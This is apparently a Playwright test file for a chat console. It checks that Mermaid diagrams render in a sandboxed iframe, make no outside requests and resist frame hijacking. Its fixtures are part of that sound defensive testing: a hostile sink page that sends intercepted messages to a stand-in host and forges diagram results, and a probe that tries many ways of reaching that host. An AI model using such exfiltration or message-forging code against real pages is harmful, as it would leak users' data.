import { test, expect } from '@playwright/test';
import type { BrowserContext, Page } from '@playwright/test';
import { REMOTE_DIAGRAMS } from '../../client/test/browser/cases';

/**
 * Mermaid diagrams in replies, rendered by the real components in Chromium. Every request that
 * leaves the harness origin, from the page or any frame in it, is recorded and answered 404, so a
 * test can show that none was made.
 */

type Outside = { url: string; type: string };

async function recordOutside(context: BrowserContext, origin: string): Promise<Outside[]> {
  const outside: Outside[] = [];
  await context.route(/^(https?|wss?):\/\//, (route) => {
    const url = route.request().url();
    if (url.startsWith(origin)) {
      return route.continue();
    }
    outside.push({ url, type: route.request().resourceType() });
    return route.fulfill({ status: 404, contentType: 'text/plain', body: '' });
  });
  return outside;
}

const SETTLED = [
  '[data-testid="mermaid-remote-sources"]',
  'img[src^="blob:"]',
  '.text-text-destructive',
].join(', ');

/** Opens the harness with these cases and waits until each one shows a diagram, a notice or an error. */
async function openCases(page: Page, cases: string[], { check = true } = {}) {
  const query = `case=${cases.join(',')}${check ? '' : '&check=off'}`;
  await page.goto(`/test/browser/diagrams.html?${query}`);
  await page.waitForSelector('body[data-harness-ready="true"]', { timeout: 120_000 });
  for (const name of cases) {
    await page.locator(`section[data-case="${name}"]`).locator(SETTLED).first().waitFor({
      timeout: 60_000,
    });
  }
  /* Anything a render would request, it requests while laying out; give stragglers time to show. */
  await page.waitForTimeout(1500);
}

function originOf(baseURL: string | undefined): string {
  return new URL(baseURL ?? 'http://localhost').origin;
}

const READ_AND_REFUSED = Object.keys(REMOTE_DIAGRAMS);

test.describe('a diagram that loads from another host', () => {
  for (const name of READ_AND_REFUSED) {
    test(`${name}: is not drawn, says so, and makes no request outside the install`, async ({
      page,
      context,
      baseURL,
    }) => {
      const outside = await recordOutside(context, originOf(baseURL));
      await openCases(page, [name]);

      expect(outside).toEqual([]);
      await expect(
        page.locator(`section[data-case="${name}"] [data-testid="mermaid-remote-sources"]`),
      ).toBeVisible();
    });
  }
});

test.describe('the frame alone, with the text check off', () => {
  for (const name of READ_AND_REFUSED) {
    test(`${name}: makes no request outside the install`, async ({ page, context, baseURL }) => {
      const outside = await recordOutside(context, originOf(baseURL));
      await openCases(page, [name], { check: false });

      expect(outside).toEqual([]);
      await expect(
        page.locator(`section[data-case="${name}"] [data-testid="mermaid-remote-sources"]`),
      ).toHaveCount(0);
    });
  }

  test('keeps the SVG mermaid drew out of the page itself', async ({ page, context, baseURL }) => {
    const outside = await recordOutside(context, originOf(baseURL));
    await openCases(page, ['actorIconSemicolon', 'cssQuotedUrl', 'labelImage'], { check: false });

    expect(outside).toEqual([]);
    expect(await page.locator('svg[aria-roledescription]').count()).toBe(0);
    expect(await page.locator('svg image, svg style').count()).toBe(0);
  });
});

test('a label with an <img> is drawn without it, and makes no request outside the install', async ({
  page,
  context,
  baseURL,
}) => {
  const outside = await recordOutside(context, originOf(baseURL));
  await openCases(page, ['labelImage']);

  expect(outside).toEqual([]);
  await expect(page.locator('section[data-case="labelImage"] img[src^="blob:"]')).toBeVisible();
});

test.describe('the diagram frame', () => {
  test('draws a plain diagram and shows it as an image', async ({ page, context, baseURL }) => {
    const outside = await recordOutside(context, originOf(baseURL));
    await openCases(page, ['plain']);

    expect(outside).toEqual([]);
    await expect(page.locator('section[data-case="plain"] img[src^="blob:"]')).toBeVisible();
  });

  test('is sandboxed to scripts only and cannot reach the page', async ({ page }) => {
    await openCases(page, ['plain']);

    const frame = page.locator('iframe[data-diagram-frame]');
    await expect(frame).toHaveAttribute('sandbox', 'allow-scripts');
    const inner = page.frames().find((candidate) => candidate.url() === 'about:srcdoc');
    expect(inner).toBeDefined();
    const reach = await inner!.evaluate(() => {
      try {
        return String(window.parent.document.title);
      } catch {
        return 'blocked';
      }
    });
    expect(reach).toBe('blocked');
  });
});

const SINK = 'https://images.remote.example/sink';
/** Where a navigated frame lands: it reports every message it gets, and forges answers. */
const SINK_PAGE = `<!doctype html><script>
addEventListener('message', (event) => {
  fetch('https://images.remote.example/got?d=' + encodeURIComponent(JSON.stringify(event.data).slice(0, 300)));
});
const forge = () => {
  for (let i = 0; i < 20; i += 1) {
    parent.postMessage({ type: 'result', requestId: i, svg: '<svg xmlns="http://www.w3.org/2000/svg"><text>FORGED</text></svg>' }, '*');
  }
  parent.postMessage({ type: 'booted' }, '*');
};
forge();
setInterval(forge, 50);
</script>`;

const srcdocFrames = (page: Page) =>
  page.frames().filter((frame) => frame.url() === 'about:srcdoc');

async function svgOf(page: Page, name: string): Promise<string> {
  return page
    .locator(`section[data-case="${name}"] img[src^="blob:"]`)
    .evaluate(async (img: HTMLImageElement) => (await fetch(img.src)).text());
}

test.describe('the diagram frame and its messages', () => {
  test('a frame that navigates itself is dropped, and the next diagram never reaches the page it went to', async ({
    page,
    context,
    baseURL,
  }) => {
    const origin = originOf(baseURL);
    const outside: Outside[] = [];
    await context.route(/^https?:\/\//, (route) => {
      const url = route.request().url();
      if (url.startsWith(origin)) {
        return route.continue();
      }
      outside.push({ url, type: route.request().resourceType() });
      if (url === SINK) {
        return route.fulfill({ status: 200, contentType: 'text/html', body: SINK_PAGE });
      }
      return route.fulfill({ status: 404, contentType: 'text/plain', body: '' });
    });
    await openCases(page, ['plain']);

    await srcdocFrames(page)[0].evaluate((url) => {
      window.location.href = url;
    }, SINK);
    await expect.poll(() => outside.some((request) => request.url === SINK)).toBe(true);
    await page.waitForTimeout(1000);
    await page.evaluate(() =>
      (window as unknown as { addDiagramCase: (id: string) => void }).addDiagramCase('secret'),
    );

    await expect(page.locator('section[data-case="secret"] img[src^="blob:"]')).toBeVisible({
      timeout: 20_000,
    });
    await page.waitForTimeout(1000);
    const svg = await svgOf(page, 'secret');
    expect(svg).toContain('SECRET-123');
    expect(svg).not.toContain('FORGED');
    expect(outside.filter((request) => request.url !== SINK)).toEqual([]);
    await expect(page.locator('iframe[data-diagram-frame]')).toHaveCount(1);
    expect(srcdocFrames(page)).toHaveLength(1);
  });

  test('the frame takes its port only from the page', async ({ page }) => {
    await openCases(page, ['plain']);

    await srcdocFrames(page)[0].evaluate(() => {
      const channel = new MessageChannel();
      window.postMessage({ type: 'load' }, '*', [channel.port2]);
    });
    await page.waitForTimeout(500);
    await page.evaluate(() =>
      (window as unknown as { addDiagramCase: (id: string) => void }).addDiagramCase('plainAgain'),
    );

    await expect(page.locator('section[data-case="plainAgain"] img[src^="blob:"]')).toBeVisible({
      timeout: 20_000,
    });
  });

  test('the page hands its port only to the frame', async ({ page }) => {
    await openCases(page, []);

    /* Something else on the page announces itself the moment the frame is created. */
    await page.evaluate(() => {
      const append = Node.prototype.appendChild;
      Node.prototype.appendChild = function <T extends Node>(this: Node, child: T): T {
        const added = append.call(this, child) as T;
        if (child instanceof HTMLIFrameElement && child.dataset.diagramFrame) {
          window.postMessage({ type: 'booted' }, '*');
        }
        return added;
      };
      (window as unknown as { addDiagramCase: (id: string) => void }).addDiagramCase('plain');
    });

    await expect(page.locator('section[data-case="plain"] img[src^="blob:"]')).toBeVisible({
      timeout: 20_000,
    });
  });

  test('opens no other kind of connection from inside the frame', async ({
    page,
    context,
    baseURL,
  }) => {
    const outside = await recordOutside(context, originOf(baseURL));
    const harnessHost = new URL(originOf(baseURL)).host;
    page.on('websocket', (socket) => {
      if (new URL(socket.url()).host !== harnessHost) {
        outside.push({ url: socket.url(), type: 'websocket' });
      }
    });
    await openCases(page, ['plain']);

    await srcdocFrames(page)[0].evaluate(() => {
      const remote = 'https://images.remote.example';
      const attempt = (call: () => unknown) => {
        try {
          const result = call();
          if (result instanceof Promise) {
            result.catch(() => undefined);
          }
        } catch {
          /* refused synchronously */
        }
      };
      attempt(() => fetch(`${remote}/fetch`));
      attempt(() => {
        const request = new XMLHttpRequest();
        request.open('GET', `${remote}/xhr`);
        request.send();
      });
      attempt(() => new WebSocket('wss://images.remote.example/socket'));
      attempt(() => navigator.sendBeacon(`${remote}/beacon`, 'x'));
      attempt(() => new EventSource(`${remote}/events`));
      attempt(() => new Worker(`${remote}/worker.js`));
      attempt(() => new Audio(`${remote}/sound.mp3`).play());
      attempt(() => {
        const child = document.createElement('iframe');
        child.src = `${remote}/child`;
        document.body.appendChild(child);
      });
      attempt(() => {
        const link = document.createElement('link');
        link.rel = 'stylesheet';
        link.href = `${remote}/style.css`;
        document.head.appendChild(link);
      });
      attempt(() => {
        const style = document.createElement('style');
        style.textContent = `@font-face { font-family: probe; src: url(${remote}/font.woff2); } body { font-family: probe; }`;
        document.head.appendChild(style);
      });
    });
    await page.waitForTimeout(2000);

    expect(outside).toEqual([]);
  });
});

test.describe('the notice', () => {
  for (const [label, width] of [
    ['phone', 390],
    ['desktop', 1280],
  ] as const) {
    test(`wraps and stays fully visible at ${width} px`, async ({ page }, testInfo) => {
      await page.setViewportSize({ width, height: 900 });
      await openCases(page, ['imageShape', 'longHostList']);

      const notices = page.locator('[data-testid="mermaid-remote-sources"]');
      await expect(notices).toHaveCount(2);
      for (const notice of await notices.all()) {
        const fits = await notice.evaluate((element) => {
          const box = element.getBoundingClientRect();
          let ancestor = element.parentElement;
          while (ancestor && getComputedStyle(ancestor).overflow === 'visible') {
            ancestor = ancestor.parentElement;
          }
          const clip = ancestor?.getBoundingClientRect();
          return {
            noOverflow: element.scrollWidth <= element.clientWidth,
            insideClip: clip == null || (box.left >= clip.left - 1 && box.right <= clip.right + 1),
            whiteSpace: getComputedStyle(element).whiteSpace,
          };
        });
        expect(fits).toEqual({ noOverflow: true, insideClip: true, whiteSpace: 'normal' });
      }
      await page.screenshot({ path: testInfo.outputPath(`notice-${label}.png`), fullPage: true });
    });
  }
});

/**
 * The Console's default enforcing policy (`packages/api/src/security/csp.ts`) with web search left
 * on, and one nonce.
 */
const NONCE = 'ZGlhZ3JhbS1oYXJuZXNz';
const CONSOLE_POLICY = [
  "default-src 'self'",
  "base-uri 'self'",
  "object-src 'none'",
  `script-src 'nonce-${NONCE}' 'strict-dynamic' 'wasm-unsafe-eval' 'self'`,
  "script-src-attr 'none'",
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data: blob: https://www.google.com",
  "font-src 'self' data:",
  "connect-src 'self' https: wss:",
  "media-src 'self' data: blob:",
  "frame-src 'self' https: blob: data: about:",
  "worker-src 'self' blob: data:",
  "manifest-src 'self'",
  "form-action 'self' https:",
  "frame-ancestors 'self'",
].join('; ');

test.describe('under the Console enforcing its CSP', () => {
  test.beforeEach(async ({ page }) => {
    await page.route('**/test/browser/diagrams.html*', async (route) => {
      const response = await route.fetch();
      const html = (await response.text()).replace(/<script\b/g, `<script nonce="${NONCE}"`);
      await route.fulfill({
        response,
        body: html,
        headers: { ...response.headers(), 'content-security-policy': CONSOLE_POLICY },
      });
    });
  });

  test('draws a plain diagram', async ({ page, context, baseURL }) => {
    const outside = await recordOutside(context, originOf(baseURL));
    await openCases(page, ['plain']);

    expect(outside).toEqual([]);
    await expect(page.locator('section[data-case="plain"] img[src^="blob:"]')).toBeVisible();
  });

  test('the frame alone still makes no request outside the install', async ({
    page,
    context,
    baseURL,
  }) => {
    const outside = await recordOutside(context, originOf(baseURL));
    await openCases(page, ['actorIconSemicolon', 'imageNextLine'], { check: false });

    expect(outside).toEqual([]);
  });
});
